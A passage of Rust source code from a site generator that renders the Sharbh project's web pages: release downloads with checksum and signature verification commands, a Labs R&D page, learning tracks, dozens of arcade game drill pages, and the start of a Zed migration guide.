        Some(rel) => {
            let mut s = format!(
                "<h1>Downloads — {}</h1>\n<p class=\"prose\">Published {} &middot; Manifest SHA-256: <code>{}</code></p>\n<div class=\"grid grid-2\">\n",
                html_escape(&rel.tag),
                html_escape(&rel.published_at),
                html_escape(&rel.manifest_sha256)
            );
            for a in &rel.artifacts {
                s.push_str(&format!(
                    "<article class=\"card\"><h3>{} {} ({})</h3><p><code>{}</code> ({} bytes)</p><p class=\"muted\">SHA-256: <code>{}</code></p><p><a class=\"btn btn-primary\" href=\"{}\">{} Download</a></p></article>\n",
                    icon("download"),
                    html_escape(&a.os),
                    html_escape(&a.arch),
                    html_escape(&a.filename),
                    a.bytes,
                    html_escape(&a.sha256),
                    html_escape(&a.url),
                    icon("download")
                ));
            }
            s.push_str(
                "</div>\n<h2>Platform Matrix (All 6 Surfaces)</h2>\n\
<p class=\"prose\">Sharbh targets native macOS, Linux, and Windows Desktop (GPUI), native iOS and Android (frozen 8-symbol C-ABI), <code>0 B JS</code> Web SSR, SSH TUI, CLI, and read-only TV.</p>\n\
<h2>Verify Signatures</h2>\n\
<p class=\"prose\">Download <code>SHA256SUMS</code>, <code>SHA256SUMS.sig</code>, and <a href=\"https://github.com/Tantrh/sharbh/blob/main/.srx/allowed_signers\"><code>.srx/allowed_signers</code></a>, then run:</p>\n\
<div class=\"code-frame cli-card\"><div class=\"code-head\"><span class=\"code-lang\">shell</span><span class=\"cli-hint\">Click command to select</span></div>\
<pre><code><span class=\"cli-line\"><span class=\"cli-cmd\">sha256sum -c SHA256SUMS</span></span>\n\
<span class=\"cli-line\"><span class=\"cli-cmd\">ssh-keygen -Y verify -f .srx/allowed_signers -I sarvex@sharbh -n file -s SHA256SUMS.sig &lt; SHA256SUMS</span></span></code></pre></div>\n",
            );
            s
        }
    };
    insert(
        "/downloads/",
        "Downloads",
        "Signed Sharbh release installers and verification commands.",
        &downloads_body,
    );

    let benchmarks_body = crate::benchmarks::render_benchmarks_page(data, resolver)?;
    insert(
        "/benchmarks/",
        "Benchmarks",
        "Sharbh target budgets, signed bench-hooks receipts, and local verification commands.",
        &benchmarks_body,
    );

    let prangri_blurb = data
        .trinity_messaging
        .as_ref()
        .map(|m| m.prangri.as_str())
        .unwrap_or("Security-hardened Apache-2.0 Shulni UI toolkit (ADR-0003) for 512 MiB ARM boards, mobile, tablet, desktop, web, and TV with Safety Capsules across 20 gates.");
    let shulni_blurb = data
        .trinity_messaging
        .as_ref()
        .map(|m| m.shulni.as_str())
        .unwrap_or("Shulni compiles explicit effects, lexical arenas, opaque secrets, and contracts to strict ISO C11 and WASI 0.3 for constrained boards, MCUs, Prangri UIs, and local AI.");
    let mandrh_blurb = data
        .trinity_messaging
        .as_ref()
        .map(|m| m.mandrh.as_str())
        .unwrap_or("Mandrh isolates autonomous agents in hardware-verified compartments with a 12-op capability ABI, sealed Tier A/B fork_world(), zero-SSH hardened Linux UKI, and channel-bound attestation (ADR-0033).");
    let mandrh_esc = html_escape(mandrh_blurb);
    let labs_body = format!(
        "<h1>Sharbh Labs (Act-2 R&amp;D)</h1>\n\
<p class=\"lead\">Sharbh follows a 90/10 <code>Sharbh Vyuha</code> boundary (Zone-2 taxonomy; Zone-1 <code>/</code> stays plain English): Act-1 <code>Sharbh</code> owns primary delivery, while gated Act-2 submodules stay isolated behind strict stop-loss gates.</p>\n\
<h2>Act-1 Permanent Pure-Rust Core (<code>Sharbh</code>)</h2>\n\
<p class=\"prose\">The <code>{ws_crates}</code>-crate <code>Tantrh/sharbh</code> workspace stays permanently in stable Rust (<code>ADR-0009</code>, <code>P-11</code>). Host security crates (<code>srxd</code>, <code>srx-kernel</code>, <code>srx-sandbox</code>, <code>srx-pty</code>, and <code>srx-mobile</code>) keep zero Cargo edges to Track B, enforced by the blocking CI <code>K-INV-15</code> check.</p>\n\
<h2>Gated Act-2 Submodules</h2>\n\
<div class=\"grid grid-3\">\n\
<article class=\"card\"><h3>Prangri (<code>pn</code>)</h3><p class=\"muted\"><code>Tantrh/prangri</code> &mdash; {prangri_esc} Zero Track A Cargo edges.</p><p><a class=\"btn\" href=\"https://prangri.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">prangri.dev {}</a></p></article>\n\
<article class=\"card\"><h3>Shulni (<code>sn</code> / <code>.sn</code>)</h3><p class=\"muted\"><code>Tantrh/shulni</code> &mdash; {shulni_esc} Zero Track A Cargo edges.</p><p><a class=\"btn\" href=\"https://shulni.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">shulni.dev {}</a></p></article>\n\
<article class=\"card\"><h3>Mandrh (<code>mn</code>)</h3><p class=\"muted\"><code>Tantrh/mandrh</code> &mdash; {mandrh_esc} Zero Track A Cargo edges.</p><p class=\"btn-row\"><a class=\"btn\" href=\"https://mandrh.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">mandrh.dev {}</a> <a class=\"btn\" href=\"https://github.com/Tantrh/mandrh\" rel=\"noopener noreferrer\" target=\"_blank\">GitHub: Tantrh/mandrh {}</a> <a class=\"btn\" href=\"{}\">ADR-0033 {}</a></p></article>\n
</div>\n\
<h2>Wave 0 Stop-Loss and Tri-State Gates</h2>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Gate</th><th>Scope</th><th>Strict Runner Command</th><th>Tri-State Output</th></tr></thead><tbody>\
<tr><td><code>G0</code></td><td><code>Blood</code> ARM64 / Cortex-M33 overhead</td><td><code>cargo xtask sn probe --require-hardware</code></td><td><code>Measured | Blocked_MissingPrereq | Failed</code></td></tr>\
<tr><td><code>G2</code></td><td>3-arm <code>7B</code>/<code>14B</code> quarterly eval (<code>N &gt;= 3</code>)</td><td><code>cargo xtask sn bench --require-models</code></td><td><code>Measured | Blocked_MissingPrereq | Failed</code></td></tr>\
<tr><td><code>G14</code></td><td><code>512 MiB</code> Pi Zero 2 W (<code>&lt;= 32 MiB</code> RSS)</td><td><code>cargo xtask sn probe --require-hardware</code></td><td><code>Measured | Blocked_MissingPrereq | Failed</code></td></tr>\
<tr><td><code>MN-0..MN-3</code></td><td><code>Mandrh</code> Two-Ring ABI (<code>mn-abi-v1</code>), <code>fork_world()</code>, and zero-SSH <code>UKI</code></td><td><code>git submodule update --init mandrh</code></td><td><code>MN-0, MN-1.1..MN-1.3, MN-2.1, MN-3.1 Measured &middot; Zero Track A Edge</code></td></tr>\
</tbody></table></div>\n\
<p class=\"prose\">Two missed quarterly cycles or a failed Wave 0 gate trigger public archival per <code>ADR-0009</code> without affecting Act-1 <code>Sharbh</code>.</p>\n\
<p class=\"prose\">Enterprise pilot inquiries: <!--email_off--><code>pilots@sharbh.dev</code><!--/email_off--> (plain text; zero trackers, zero forms).</p>\n\
<p><a class=\"btn\" href=\"{}\">Benchmarks {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a> <a class=\"btn\" href=\"{}\">Venture Readiness {}</a></p>\n\
<aside class=\"card\" aria-label=\"Act-2 Labs federated studios\">\n\
<div class=\"eyebrow\">ACT-2 LABS (&le; 10%) &middot; TRACK A ZERO-DEPENDENCY INDEPENDENCE (ADR-0009)</div>\n\
<p class=\"muted\">Sharbh Track A stays permanently in pure Rust with zero Cargo edges to Track B. Explore optional federated studios separately: <a href=\"https://shulni.dev/learn/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni Compiler Studio</a> (<code>Real Compiler Front-End &middot; SMT Proof Runs Locally</code>) &middot; <a href=\"https://prangri.dev/play/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri SBC Studio</a> (<code>Real Software Framebuffer &middot; OS Bridges Run Locally</code>) &middot; <a href=\"https://mandrh.dev/play/studio/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh Compartment Studio</a> (<code>Real #![no_std] Capability Simulator &middot; Hardware UKI Runs Locally</code>).</p>\n\
</aside>\n",
        icon("external-link"),
        icon("external-link"),
        icon("external-link"),
        icon("external-link"),
        resolver.href("/docs/adr/0033-mandrh/"),
        icon("arrow-right"),
        resolver.href("/benchmarks/"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/venture/"),
        icon("arrow-right"),
        ws_crates = data.workspace_crate_count,
        prangri_esc = html_escape(prangri_blurb),
        shulni_esc = html_escape(shulni_blurb),
    );
    insert(
        "/labs/",
        "Sharbh Labs (Act-2)",
        "90/10 Tantrh posture, permanent Track A Rust boundary, and Wave 0 stop-loss gates.",
        &labs_body,
    );
    insert(
        "/journeys/",
        "Journeys",
        "Executable developer journey flows and six-surface wireframe atlases.",
        &render_journeys_page(data, &p, resolver),
    );

    let brand_body = render_brand_page(resolver, &p, ctx.target, data);
    insert(
        "/brand/",
        "Brand Kit",
        "Sharbh Precision Foundry tokens, 10-family Tantrh studio, and visual asset gallery.",
        &brand_body,
    );

    let fonts_body = render_fonts_specimen_page(resolver, ctx.target, &p);
    insert(
        "/fonts/",
        "Sharbh Nerd Font Live Specimen",
        "Zero-JS interactive specimen for Sharbh clean-room Apache-2.0 Nerd Fonts and WOFF 1.0 slices.",
        &fonts_body,
    );

    insert(
        "/learn/",
        "Learn Sharbh",
        "Three-door onboarding hub, role tracks, and pure-HTML/CSS drills.",
        &render_learn_hub(&data.scenarios, &href_fn, "/learn/play"),
    );
    if let Some(qs_doc) = data.learn_handbooks.get("quickstart") {
        let ren = render_markdown_doc_with_assets(
            &qs_doc.body_md,
            &resolver.base_path,
            Some("learn"),
            &route_map,
            &resolver.asset_versions,
        );
        let qs_body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Learn</a> / Quickstart</p>\n\
<article class=\"prose\">\n{}\n</article>\n",
            href_fn("/"),
            href_fn("/learn/"),
            ren.html,
        );
        insert(
            "/learn/quickstart/",
            "Sharbh 5-Minute Quickstart",
            "Run one offline smoke command and start contributing without Docker or SSH keys.",
            &qs_body,
        );
    }
    for track in PERSONA_TRACKS {
        let rendered_hb = data.learn_handbooks.get(track.slug).map(|doc| {
            (
                doc,
                render_markdown_doc_with_assets(
                    &doc.body_md,
                    &resolver.base_path,
                    Some("learn"),
                    &route_map,
                    &resolver.asset_versions,
                ),
            )
        });
        let hb_ref = rendered_hb.as_ref().map(|(doc, ren)| (*doc, ren));
        let html = render_persona_track(
            track,
            &data.scenarios,
            &route_map,
            &href_fn,
            "/learn/play",
            hb_ref,
        );
        insert(
            &format!("/learn/{}/", track.slug),
            track.title,
            track.summary,
            &html,
        );
    }
    insert(
        "/reference/",
        "Source-Verified Reference",
        "CLI commands, workspace crates, diagnostics, environment variables, and governance links.",
        &render_reference_page(&p, mode, data, resolver),
    );
    if !data.katas.is_empty() {
        insert(
            "/learn/katas/",
            "Sharbh Onboarding Katas",
            "Offline rustc_test exercises in a gitignored local scratch workspace.",
            &render_learn_katas(SiteTarget::Website, data, resolver),
        );
    }
    for (slug, doc) in &data.learn_handbooks {
        if slug == "quickstart" || PERSONA_TRACKS.iter().any(|t| t.slug == slug) {
            continue;
        }
        let ren = render_markdown_doc_with_assets(
            &doc.body_md,
            &resolver.base_path,
            Some("learn"),
            &route_map,
            &resolver.asset_versions,
        );
        let body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Learn</a> / {}</p>\n\
<article class=\"prose\">\n{}\n</article>\n",
            href_fn("/"),
            href_fn("/learn/"),
            html_escape(&doc.title),
            ren.html,
        );
        insert(&format!("/learn/{slug}/"), &doc.title, &doc.summary, &body);
    }
    let play_replay_href = if resolver.replay_sri.is_some() {
        Some(resolver.href("/contain/replay/"))
    } else {
        None
    };
    insert(
        "/learn/play/",
        "Interactive Drills",
        "Pure-HTML/CSS Sharbh learning drills.",
        &render_play_hub(
            &data.scenarios,
            &href_fn,
            "/learn/play",
            play_replay_href.as_deref(),
        ),
    );
    let studio_meta_html = page_shell_with_meta(
        &ctx,
        "/learn/studio/",
        "Developer Proof Studio",
        "Airlocked 4-tab Rust-WASM studio: Policy & Org Lock, Air-Gap QR V1-V12, verified JSON grammar traces, and sensitive vaults.",
        &render_policy_studio_page(data, resolver),
        ShellMeta {
            og_image: Some("og/studio.png"),
            ..ShellMeta::default()
        },
    );
    let arcade_on = resolver.arcade_integrity.is_some();
    for sc in &data.scenarios {
        let html = render_drill(
            sc,
            &data.scenarios,
            &route_map,
            &href_fn,
            "/learn/play",
            arcade_on,
        );
        insert(
            &format!("/learn/play/{}/", sc.game),
            &sc.title,
            &sc.subtitle,
            &html,
        );
    }
    let flagship_on = resolver.flagship_assets.is_some();
    insert(
        "/learn/play/metro/",
        "Metro Rail (Flagship Runner)",
        "Tier-2 WebGL2 PBR 3-lane Endless Runner with exo-courier rig and wet-rail reflections.",
        &render_flagship_page("metro", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/vault/",
        "Obsidian Vault (Flagship Match-3)",
        "Tier-2 WebGL2 PBR refractive crystal Match-3 with containment seals and special combos.",
        &render_flagship_page("vault", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/breaker/",
        "Vault Breaker (Flagship Brick-Breaker)",
        "Tier-2 WebGL2 PBR 3D physics Brick-Breaker with security gates, laser bolts, and refractive crystals.",
        &render_flagship_page("breaker", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/bastion/",
        "Cyber Bastion (Flagship Tower Defense)",
        "Tier-2 WebGL2 PBR 3D Tactical Tower Defense with Cedar Firewall EMP pulses and refractive Prism Spires.",
        &render_flagship_page("bastion", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/pinball/",
        "Cyber Pinball (Flagship Pinball)",
        "Tier-2 WebGL2 PBR 3D Tactical Pinball with Cedar Lock 3-ball multiball and neon slingshots.",
        &render_flagship_page("pinball", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/drift/",
        "Cyber Drift (Flagship Drift Racer)",
        "Tier-2 WebGL2 PBR 3D isometric time-trial racer with Slipstream apex gates and Nitro boost.",
        &render_flagship_page("drift", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/vanguard/",
        "Cyber Vanguard (Flagship Space Shooter)",
        "Tier-2 WebGL2 PBR 3D space rail-shooter with Aegis Overdrive, asteroids, and Dreadnought cores.",
        &render_flagship_page("vanguard", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/green/",
        "Cyber Green (Flagship Mini-Golf)",
        "Tier-2 WebGL2 PBR 3D isometric mini-golf with holo-boost strips and moving sweeper gates.",
        &render_flagship_page("green", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/billiards/",
        "Cyber Cue (Flagship Billiards)",
        "Tier-2 WebGL2 PBR 3D isometric billiards with Laser Sight preview and precision pot bonus.",
        &render_flagship_page("billiards", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/bowling/",
        "Cyber Bowl (Flagship Bowling)",
        "Tier-2 WebGL2 PBR 3D ten-pin bowling with Laser Pin lane guidance and domino pin physics.",
        &render_flagship_page("bowling", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/hockey/",
        "Cyber Rink (Flagship Air Hockey)",
        "Tier-2 WebGL2 PBR 3D air hockey with Laser Dash bursts and first-to-7 arena matches.",
        &render_flagship_page("hockey", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/stack/",
        "Cyber Stack (Flagship Stacker)",
        "Tier-2 WebGL2 PBR 3D tetromino stacker with wall kicks, ghost projection, and Cedar Lock purge.",
        &render_flagship_page("stack", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/maze/",
        "Cyber Maze (Flagship Neon Maze)",
        "Tier-2 WebGL2 PBR 3D neon maze with Power Cores, 4 AI Sentinels, and Cedar Pulse.",
        &render_flagship_page("maze", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/cycle/",
        "Cyber Cycle (Flagship Light-Cycles)",
        "Tier-2 WebGL2 PBR 3D neon light-cycles arena with 3 AI rivals and Cedar Jump.",
        &render_flagship_page("cycle", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/roll/",
        "Cyber Roll (Flagship Marble Sky-Run)",
        "Tier-2 WebGL2 PBR 3D neon marble sky-run with moving bridges, gems, and Cedar Magnet.",
        &render_flagship_page("roll", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/cross/",
        "Cyber Cross (Flagship Lane-Hopper)",
        "Tier-2 WebGL2 PBR 3D neon lane-hopper with hover-traffic, plasma river rafts, and Cedar Freeze.",
        &render_flagship_page("cross", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/tank/",
        "Cyber Tank (Flagship Tank Arena)",
        "Tier-2 WebGL2 PBR 3D neon tank arena with ricochet shells, cover monoliths, and Cedar Shield.",
        &render_flagship_page("tank", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/hop/",
        "Cyber Hop (Flagship Iso-Pyramid)",
        "Tier-2 WebGL2 PBR 3D neon iso-pyramid with Warp Discs, chasing orbs, and Cedar Freeze.",
        &render_flagship_page("hop", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/invade/",
        "Cyber Invade (Flagship Formation Defender)",
        "Tier-2 WebGL2 PBR 3D neon formation invaders with diving raiders, bunkers, and Cedar Aegis.",
        &render_flagship_page("invade", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/bomber/",
        "Cyber Bomber (Flagship Grid Bomber)",
        "Tier-2 WebGL2 PBR 3D neon grid bomber with chain blasts, hover-drones, and Cedar Blast.",
        &render_flagship_page("bomber", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/meteor/",
        "Cyber Meteor (Flagship Vector Meteor Field)",
        "Tier-2 WebGL2 PBR 3D toroidal meteor field with 3-tier splits, saucers, and Cedar Pulse.",
        &render_flagship_page("meteor", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/missile/",
        "Cyber Missile (Flagship Sky Shield)",
        "Tier-2 WebGL2 PBR 3D missile defense with 6 geodesic cities, MIRV splitters, and Cedar Dome.",
        &render_flagship_page("missile", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/lander/",
        "Cyber Lander (Flagship Lunar Lander)",
        "Tier-2 WebGL2 PBR 3D lunar descent with crosswind, finite fuel, 3 landing pads, and Cedar Hover.",
        &render_flagship_page("lander", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/viper/",
        "Cyber Viper (Flagship Fungal Viper)",
        "Tier-2 WebGL2 PBR 3D centipede shooter with splitting chains, fungal crystals, spider bonus, and Cedar Sweep.",
        &render_flagship_page("viper", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/vortex/",
        "Cyber Vortex (Flagship Web Vortex)",
        "Tier-2 WebGL2 PBR 3D tube shooter with 12-lane web tunnels, Flippers, Tankers, Pulsars, and Cedar Zapper.",
        &render_flagship_page("vortex", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/dig/",
        "Cyber Dig (Flagship Subterranean Dig)",
        "Tier-2 WebGL2 PBR 3D subterranean tunneler with strata carving, harpoon inflation, falling boulders, and Cedar Seismic.",
        &render_flagship_page("dig", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/defend/",
        "Cyber Defend (Flagship Horizon Defender)",
        "Tier-2 WebGL2 PBR 3D wrap-around planet defender with colonist rescue, Landers, Mutants, minimap radar, and Cedar Smart Bomb.",
        &render_flagship_page("defend", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/joust/",
        "Cyber Joust (Flagship Sky Joust)",
        "Tier-2 WebGL2 PBR 3D aerial lance dueler with suspended neon platforms, hatching eggs, rival knights, and Cedar Lance.",
        &render_flagship_page("joust", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/climb/",
        "Cyber Climb (Flagship Girder Climb)",
        "Tier-2 WebGL2 PBR 3D neon girder climber with sloped decks, plasma ladders, rolling energy barrels, Neon Hammer, and Cedar Hammer.",
        &render_flagship_page("climb", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/blitz/",
        "Cyber Blitz (Flagship Arena Blitz)",
        "Tier-2 WebGL2 PBR 3D neon arena survivor with Grunt drones, knockback Hulks, Electrode pylons, ally rescue chains, and Cedar Nova.",
        &render_flagship_page("blitz", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/slice/",
        "Cyber Slice (Flagship Territory Slice)",
        "Tier-2 WebGL2 PBR 3D neon territory slicer with BFS flood-fill capture, bouncing Qix core, Sparx sentinels, 2x slow-draw, and Cedar Freeze.",
        &render_flagship_page("slice", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/burst/",
        "Cyber Burst (Flagship Orb Burst)",
        "Tier-2 WebGL2 PBR 3D neon odd-r hex orb cannon with bank-shot aim guide, BFS cluster clear, ceiling anchor drops, and Cedar Prism wild orb.",
        &render_flagship_page("burst", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/dash/",
        "Cyber Dash (Flagship Gem Dash)",
        "Tier-2 WebGL2 PBR 3D neon subterranean cavern digger with falling boulders, diagonal roll physics, firefly patrols, gem quota, and Cedar Anchor.",
        &render_flagship_page("dash", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/slide/",
        "Cyber Slide (Flagship Ice Slide)",
        "Tier-2 WebGL2 PBR 3D neon ice-block slider arena with kickable sliding blocks, drone crush chains, diamond triad bonus, wall shakes, and Cedar Quake.",
        &render_flagship_page("slide", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/vial/",
        "Cyber Vial (Flagship Vial Purge)",
        "Tier-2 WebGL2 PBR 3D neon capsule-and-virus purge chamber with 4-cell run clears, gravity cascades, and Cedar Sanitize.",
        &render_flagship_page("vial", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/raid/",
        "Cyber Raid (Flagship Canyon Raid)",
        "Tier-2 WebGL2 PBR 3D vertical-scrolling canyon jet raid with banking channels, fuel depots, bridge runs, and Cedar Refuel.",
        &render_flagship_page("raid", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/lode/",
        "Cyber Lode (Flagship Lode Run)",
        "Tier-2 WebGL2 PBR 3D neon brick-digging platformer with ladders, monkey bars, gold vaults, sentries, and Cedar Lock.",
        &render_flagship_page("lode", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/rover/",
        "Cyber Rover (Flagship Lunar Patrol)",
        "Tier-2 WebGL2 PBR 3D side-scrolling lunar patrol buggy with crater jumps, boulders, saucers, twin cannons, and Cedar Shield.",
        &render_flagship_page("rover", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/heli/",
        "Cyber Heli (Flagship Choplifter)",
        "Tier-2 WebGL2 PBR 3D side-view rescue helicopter with bunker cracking, hostage airlift, AA tanks, drones, and Cedar Flare.",
        &render_flagship_page("heli", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/lift/",
        "Cyber Lift (Flagship Elevator Action)",
        "Tier-2 WebGL2 PBR 3D elevator shaft infiltrator modeling process-compartment floor isolation and Cedar Vault extraction.",
        &render_flagship_page("lift", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/dive/",
        "Cyber Dive (Flagship Abyss Rescue)",
        "Tier-2 WebGL2 PBR 3D deep-sea submarine rescue with oxygen gauge, divers, sharks, rival subs, torpedoes, and Cedar Sonar.",
        &render_flagship_page("dive", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/dome/",
        "Cyber Dome (Flagship Star Castle)",
        "Tier-2 WebGL2 PBR 3D orbital ring siege with 3 concentric counter-rotating shields, central plasma core, homing mines, and Cedar Lance.",
        &render_flagship_page("dome", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/fort/",
        "Cyber Fort (Flagship Neon Fortress)",
        "Tier-2 WebGL2 PBR 3D isometric fortress trench assault with altitude shadow, barrier gates, fuel silos, turrets, and Cedar Phase.",
        &render_flagship_page("fort", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/disc/",
        "Cyber Disc (Flagship Neon Disc)",
        "Tier-2 WebGL2 PBR 3D dual-court disc duel with bank-shot ricochets, shatterable barrier shields, parry deflects, and Cedar Ricochet.",
        &render_flagship_page("disc", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/chef/",
        "Cyber Chef (Flagship Neon Chef)",
        "Tier-2 WebGL2 PBR 3D multi-floor girder kitchen slab-cascade platformer with ladders, pepper stuns, drones, and Cedar Pepper.",
        &render_flagship_page("chef", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/serve/",
        "Cyber Serve (Flagship Neon Serve)",
        "Tier-2 WebGL2 PBR 3D parallel-counter synth-bar arcade with advancing patrons, sliding energy mugs, returning empty catches, and Cedar Tap.",
        &render_flagship_page("serve", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/rally/",
        "Cyber Rally (Flagship Neon Rally)",
        "Tier-2 WebGL2 PBR 3D maze-chase flag-rally arcade with fuel budgets, smoke screens, pursuing chasers, and Cedar Smoke.",
        &render_flagship_page("rally", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/pipe/",
        "Cyber Pipe (Flagship Neon Pipe)",
        "Tier-2 WebGL2 PBR 3D conduit routing grid with plasma fluid flow, cross-pipe bonuses, preview queue, and Cedar Freeze.",
        &render_flagship_page("pipe", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/sweep/",
        "Cyber Sweep (Flagship Neon Sweep)",
        "Tier-2 WebGL2 PBR 3D hazard-grid minesweeper defusal arcade with flood reveal, flag chords, and Cedar Probe.",
        &render_flagship_page("sweep", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/push/",
        "Cyber Push (Flagship Neon Push)",
        "Tier-2 WebGL2 PBR 3D Sokoban warehouse crate-docking puzzle with step undo and Cedar Magnet.",
        &render_flagship_page("push", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/flip/",
        "Cyber Flip (Flagship Neon Flip)",
        "Tier-2 WebGL2 PBR 3D 5x5 Lights-Out relay matrix toggle puzzle with GF(2) involution and Cedar Lock.",
        &render_flagship_page("flip", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/lock/",
        "Cyber Lock (Flagship Neon Lock)",
        "Tier-2 WebGL2 PBR 3D 4-ring coupled tumbler dial puzzle with 180-degree flips and Cedar Pin.",
        &render_flagship_page("lock", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/beam/",
        "Cyber Beam (Flagship Neon Beam)",
        "Tier-2 WebGL2 PBR 3D 6x6 laser-mirror optical routing puzzle with live tracing and Cedar Align.",
        &render_flagship_page("beam", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/sort/",
        "Cyber Sort (Flagship Neon Sort)",
        "Tier-2 WebGL2 PBR 3D 3-pillar Tower of Hanoi disk sort puzzle with optimal cycle hint and Cedar Lift.",
        &render_flagship_page("sort", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/peg/",
        "Cyber Peg (Flagship Neon Peg)",
        "Tier-2 WebGL2 PBR 3D 5x5 peg solitaire jump-capture puzzle with bitmask state and Cedar Jump.",
        &render_flagship_page("peg", &href_fn, flagship_on),
    );
    insert(
        "/learn/play/pair/",
        "Cyber Pair (Flagship Neon Pair)",
        "Tier-2 WebGL2 PBR 3D 4x3/4x4 memory pair-match matrix with deterministic shuffle and Cedar Scan.",
        &render_flagship_page("pair", &href_fn, flagship_on),
    );

    let zed_body = render_zed_delta_page(resolver, &p, mode);
    insert(
        "/zed/",
        "Zed & Delta Parity",
        "Clean-room Zed Editor and Zed Delta parity across views, workflows, settings, CLI DX, and provenance.",
        &zed_body,
    );
    let migrate_zed_body = format!(
        "<h1>Migrate from Zed Editor &amp; Zed Delta</h1>\n\
<p class=\"lead\">Keep your modal workflows, <code>.zed/</code> configs, and sub-commit agent provenance while moving to pure Rust under <code>Apache-2.0</code> with zero proprietary cloud lock-in.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>Zed &amp; Zed Delta</th><th>Sharbh Pure Rust (Checkpoint 0H)</th></tr></thead><tbody>\
<tr><td>Configs &amp; Styles</td><td><code>settings.json</code>, <code>keymap.json</code>, <code>debug.json</code>, <code>snippets.json</code></td><td>Passive JSONC importers with tighten-only merge and unsafe-key stripping</td></tr>\
<tr><td>Provenance</td><td>Closed <code>DeltaDB</code> + <code>AGPL-3.0</code> <code>delta-claude</code></td><td>Clean-room <code>DeltaLog</code> + <code>srxd</code> RPCs (<code>0x00B8..=0x00BF</code>) + atomic <code>delta_state.json</code> (<code>0600</code>, <code>O_NOFOLLOW</code>) + keyed BLAKE3 prompt digests</td></tr>\
<tr><td>Collaboration</td><td><code>delta.dev</code> / <code>zed.dev</code> cloud links</td><td>Clean-room <code>Apache-2.0</code> <code>srx-collab-worker</code> + Multiplayer Threads RPCs (<code>0x00D0..=0x00D4</code>, <code>COLLAB_LIVE_V1</code>) + self-hosted <code>srx://thread/&lt;id&gt;?relay=&lt;url&gt;</code> with <code>500 ms</code> confirmation dwell (proprietary clouds refused)</td></tr>\
<tr><td>CLI DX</td><td><code>zed [path:line:col]</code>, <code>--diff</code>, <code>--wait</code></td><td><code>srx [path:line:col]</code>, <code>srx zed {{import,audit}}</code>, <code>srx delta {{record,worktrees,comments,status,log,blame,fork,switch,rewind,comment,audit,share}}</code>, <code>srx collab {{join,leave,follow,voice,cursors}}</code></td></tr>\
<tr><td>Surfaces</td><td>Desktop GUI, CLI</td><td>GPUI Desktop (<code>Thread</code> and <code>IDE</code> modes), Ratatui SSH TUI (<code>/zed</code>, <code>/delta</code>), zero-JS Web (<code>/delta/thread?thread=&amp;worktree=&amp;blame=</code>, read-only <code>/api/v1/daemon/collab/cursors</code>), native SwiftUI (<code>app/apple</code>) &amp; Jetpack Compose (<code>app/android</code>) Delta views, TV kiosk read-only mode</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Import and audit configs passively: <code>srx zed import . --json</code> and <code>srx delta audit . --json</code></li>\
<li>Inspect live provenance in TUI or Web: run <code>/delta status</code> or visit <code>/delta?worktree=&amp;blame=</code></li>\
